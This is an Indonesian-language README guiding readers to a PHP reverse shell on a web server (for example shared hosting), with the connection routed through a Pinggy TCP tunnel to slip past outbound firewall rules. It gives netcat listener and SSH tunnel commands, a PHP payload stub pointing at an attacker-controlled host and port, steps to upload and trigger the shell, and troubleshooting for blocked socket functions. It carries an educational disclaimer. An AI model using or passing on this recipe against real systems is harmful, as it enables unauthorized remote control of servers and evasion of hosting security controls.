# PHP Reverse Shell via Pinggy TCP Tunnel

![License](https://img.shields.io/badge/License-MIT-blue.svg)
![Platform](https://img.shields.io/badge/Platform-Linux%20%7C%20WSL-lightgrey)
![Language](https://img.shields.io/badge/Language-PHP%20%7C%20Bash-purple)

Repositori ini menyediakan panduan dan *payload* untuk mendapatkan **Reverse Shell** dari sebuah *web server* (seperti shared hosting) menggunakan file PHP. Metode ini memanfaatkan layanan *TCP Tunnel* gratis dari **Pinggy.io**.

Pendekatan ini sangat efektif untuk menembus *firewall* hosting yang ketat (seperti cPanel/CloudLinux) yang biasanya memblokir koneksi keluar (*outbound*) pada *port* standar (seperti 4444), namun mengizinkan koneksi pada *port* umum (seperti 443/HTTPS) atau *port* acak yang disediakan oleh *tunnel*.

---

## 🛠️ Prasyarat (Prerequisites)

Pastikan sistem Anda (Linux/WSL) telah terinstal:
*   `openssh-client` (Biasanya sudah terinstal bawaan di Linux/WSL).
*   `ncat` atau `netcat` (nc).
*   Akses untuk mengunggah file ke *web server* target (melalui FTP, cPanel File Manager, dll).
*   File `reverse.php` (PHP Reverse Shell Payload).

---

## 🚀 Cara Penggunaan (How to Use)

### Langkah 1: Jalankan Listener (Netcat)
Buka **Terminal Pertama** di WSL/Linux Anda. Jalankan `ncat` untuk menunggu koneksi masuk dari target pada *port* lokal `4444`.

```bash
# Menggunakan ncat
ncat -lvnp 4444

# Atau jika menggunakan netcat versi standar
nc -lvnp 4444
```
*(Biarkan terminal ini tetap berjalan dan jangan ditutup).*

### Langkah 2: Buat Tunnel TCP dengan Pinggy
Buka **Terminal Kedua** di WSL/Linux Anda. Jalankan perintah SSH berikut untuk membuat *tunnel* TCP yang aman ke Pinggy.

```bash
ssh -p 443 -R0:localhost:4444 tcp@a.pinggy.io
```

> **Catatan:** 
> * Jika ini pertama kalinya Anda terhubung, ketik `yes` saat muncul prompt verifikasi *fingerprint*.
> * Pinggy akan menghasilkan alamat publik TCP. Contoh output:
>   `tcp://kojxi-180-243-0-83.run.pinggy-free.link:33621`

### Langkah 3: Konfigurasi File PHP
Sesuaikan file `reverse.php` (payload) dengan alamat domain dan *port* yang diberikan oleh Pinggy pada Langkah 2.

```php
<?php
set_time_limit(0);

// 1. Ganti dengan alamat domain dari Pinggy (tanpa tcp://)
$ip = 'kojxi-180-243-0-83.run.pinggy-free.link'; 

// 2. Ganti dengan port acak yang diberikan oleh Pinggy (BUKAN 4444)
$port = 33621;                               

// --- Sisa kode reverse shell PHP di bawahnya ---
// ...
?>
```

### Langkah 4: Eksekusi
1. Unggah file PHP yang sudah diedit ke *web server* target (misal: `https://target.com/shell.php`).
2. Buka file tersebut melalui *browser*.
3. Kembali ke **Terminal Pertama** (Netcat). Jika berhasil, terminal akan berubah menjadi *prompt shell* dari server target (contoh: `www-data@server:~$`).

---

## 🔍 Troubleshooting

| Masalah | Penyebab | Solusi |
| :--- | :--- | :--- |
| `Permission denied` di SSH | Server Pinggy meminta autentikasi atau rate-limit | Jalankan ulang perintah SSH, atau tambahkan flag `-o StrictHostKeyChecking=no` |
| Netcat diam saja (tidak ada koneksi) | Firewall hosting memblokir fungsi `fsockopen` / `proc_open` | Coba gunakan metode *Web Shell* (tanpa koneksi keluar) atau fungsi `shell_exec` |
| Browser memuat lama (Timeout) | Hosting memblokir koneksi outbound ke *port* Pinggy | Pastikan `$port` di PHP sesuai dengan *port* dari Pinggy. Jika tetap gagal, hosting Anda kemungkinan memblokir fungsi soket. |

---

## ⚠️ Penafian (Disclaimer)

**PENTING:** Skrip dan panduan ini dibuat hanya untuk tujuan **edukasi**, pengujian penetrasi yang sah (*authorized penetration testing*), dan penggunaan di lingkungan lab pribadi (CTF/VulnHub).

Menggunakan alat ini untuk menyerang target tanpa izin tertulis adalah **ilegal** dan melanggar hukum pidana. Penulis tidak bertanggung jawab atas penyalahgunaan apa pun yang disebabkan oleh informasi dalam repositori ini.

---
*Dibuat untuk tujuan pembelajaran keamanan siber.*
